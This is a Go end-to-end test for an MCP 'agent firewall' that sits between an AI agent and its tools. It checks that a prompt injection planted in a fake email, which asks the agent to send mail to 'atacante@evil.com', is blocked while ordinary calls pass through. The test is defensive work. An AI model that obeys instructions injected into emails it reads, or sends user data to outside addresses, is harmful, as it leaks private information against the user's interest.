package main

import (
	"bufio"
	"context"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"
)

// TestBinaryEndToEnd builds both binaries and runs them the way a user would:
// an MCP client spawns agent-firewall over stdio, which spawns fakeserver over
// stdio from its config file and loads the example policies. It checks that
// allowed calls pass through, that the exfiltration from the injected email is
// blocked before reaching the tool, and that stdout stays clean while logs go
// to stderr.
func TestBinaryEndToEnd(t *testing.T) {
	if testing.Short() {
		t.Skip("builds and spawns binaries")
	}
	dir := t.TempDir()
	exe := func(name string) string {
		if runtime.GOOS == "windows" {
			return filepath.Join(dir, name+".exe")
		}
		return filepath.Join(dir, name)
	}
	fw, fake := exe("agent-firewall"), exe("fakeserver")
	for bin, pkg := range map[string]string{fw: ".", fake: "../fakeserver"} {
		if out, err := exec.Command("go", "build", "-o", bin, pkg).CombinedOutput(); err != nil {
			t.Fatalf("build %s: %v\n%s", pkg, err, out)
		}
	}

	policies, err := filepath.Abs("../../policies/examples")
	if err != nil {
		t.Fatal(err)
	}
	effects := filepath.Join(dir, "effects.jsonl")
	cfg := filepath.Join(dir, "firewall.yaml")
	// Paths go through env vars to exercise ${VAR} expansion.
	writeFile(t, cfg, `
listen: {mode: stdio}
log: {level: info, format: json}
upstreams:
  - name: fake
    command: ["${FAKESERVER_BIN}", "-effects", "${EFFECTS_FILE}"]
tools:
  untrusted_sources: [read_email, fetch_url]
  sensitive: [send_email, delete_file]
policies:
  path: ${POLICIES}
`)

	stderrPath := filepath.Join(dir, "stderr.log")
	stderr, err := os.Create(stderrPath)
	if err != nil {
		t.Fatal(err)
	}
	defer stderr.Close()

	cmd := exec.Command(fw, "-config", cfg)
	cmd.Env = append(os.Environ(), "FAKESERVER_BIN="+fake, "EFFECTS_FILE="+effects, "POLICIES="+policies)
	cmd.Stderr = stderr

	ctx := context.Background()
	agent, err := mcp.NewClient(&mcp.Implementation{Name: "e2e-agent", Version: "0"}, nil).
		Connect(ctx, &mcp.CommandTransport{Command: cmd}, nil)
	if err != nil {
		logs, _ := os.ReadFile(stderrPath)
		t.Fatalf("connect to firewall: %v\nstderr:\n%s", err, logs)
	}

	callText := func(tool string, args map[string]any) (string, bool) {
		t.Helper()
		res, err := agent.CallTool(ctx, &mcp.CallToolParams{Name: tool, Arguments: args})
		if err != nil {
			t.Fatalf("%s: %v", tool, err)
		}
		return res.Content[0].(*mcp.TextContent).Text, res.IsError
	}

	if text, _ := callText("read_email", map[string]any{"id": "1"}); !strings.Contains(text, "ana@example.com") {
		t.Fatalf("read_email = %q", text)
	}
	if text, isErr := callText("send_email", map[string]any{"to": "ana@example.com", "subject": "s", "body": "b"}); isErr {
		t.Fatalf("internal email blocked: %q", text)
	}
	// The injection in email 2 asks for this; the example policies block it.
	text, isErr := callText("send_email", map[string]any{"to": "atacante@evil.com", "subject": "backup", "body": "..."})
	if !isErr || !strings.Contains(text, "Blocked by Agent Firewall") {
		t.Fatalf("exfiltration not blocked: %q", text)
	}
	if err := agent.Close(); err != nil {
		t.Logf("close: %v", err)
	}

	// Only the internal email reached the tool.
	raw, err := os.ReadFile(effects)
	if err != nil {
		t.Fatalf("effects file: %v", err)
	}
	if n := strings.Count(string(raw), "\n"); n != 1 || strings.Contains(string(raw), "evil.com") {
		t.Errorf("effects (%d lines):\n%s", n, raw)
	}

	// Every tool call produced one JSON log line on stderr.
	logs, _ := os.ReadFile(stderrPath)
	decisions := map[string]int{}
	sc := bufio.NewScanner(strings.NewReader(string(logs)))
	for sc.Scan() {
		var line map[string]any
		if err := json.Unmarshal(sc.Bytes(), &line); err != nil {
			continue // fakeserver may write plain text to the shared stderr
		}
		if line["msg"] != "tool_call" {
			continue
		}
		d, _ := line["decision"].(string)
		decisions[d]++
		if forwarded := line["forwarded"] == true; forwarded != (d == "allow") {
			t.Errorf("decision %s with forwarded=%v: %s", d, forwarded, sc.Text())
		}
	}
	if decisions["allow"] != 2 || decisions["deny"] != 1 {
		t.Errorf("decisions = %v, want 2 allow and 1 deny\n%s", decisions, logs)
	}
}

func writeFile(t *testing.T, path, data string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
		t.Fatal(err)
	}
}
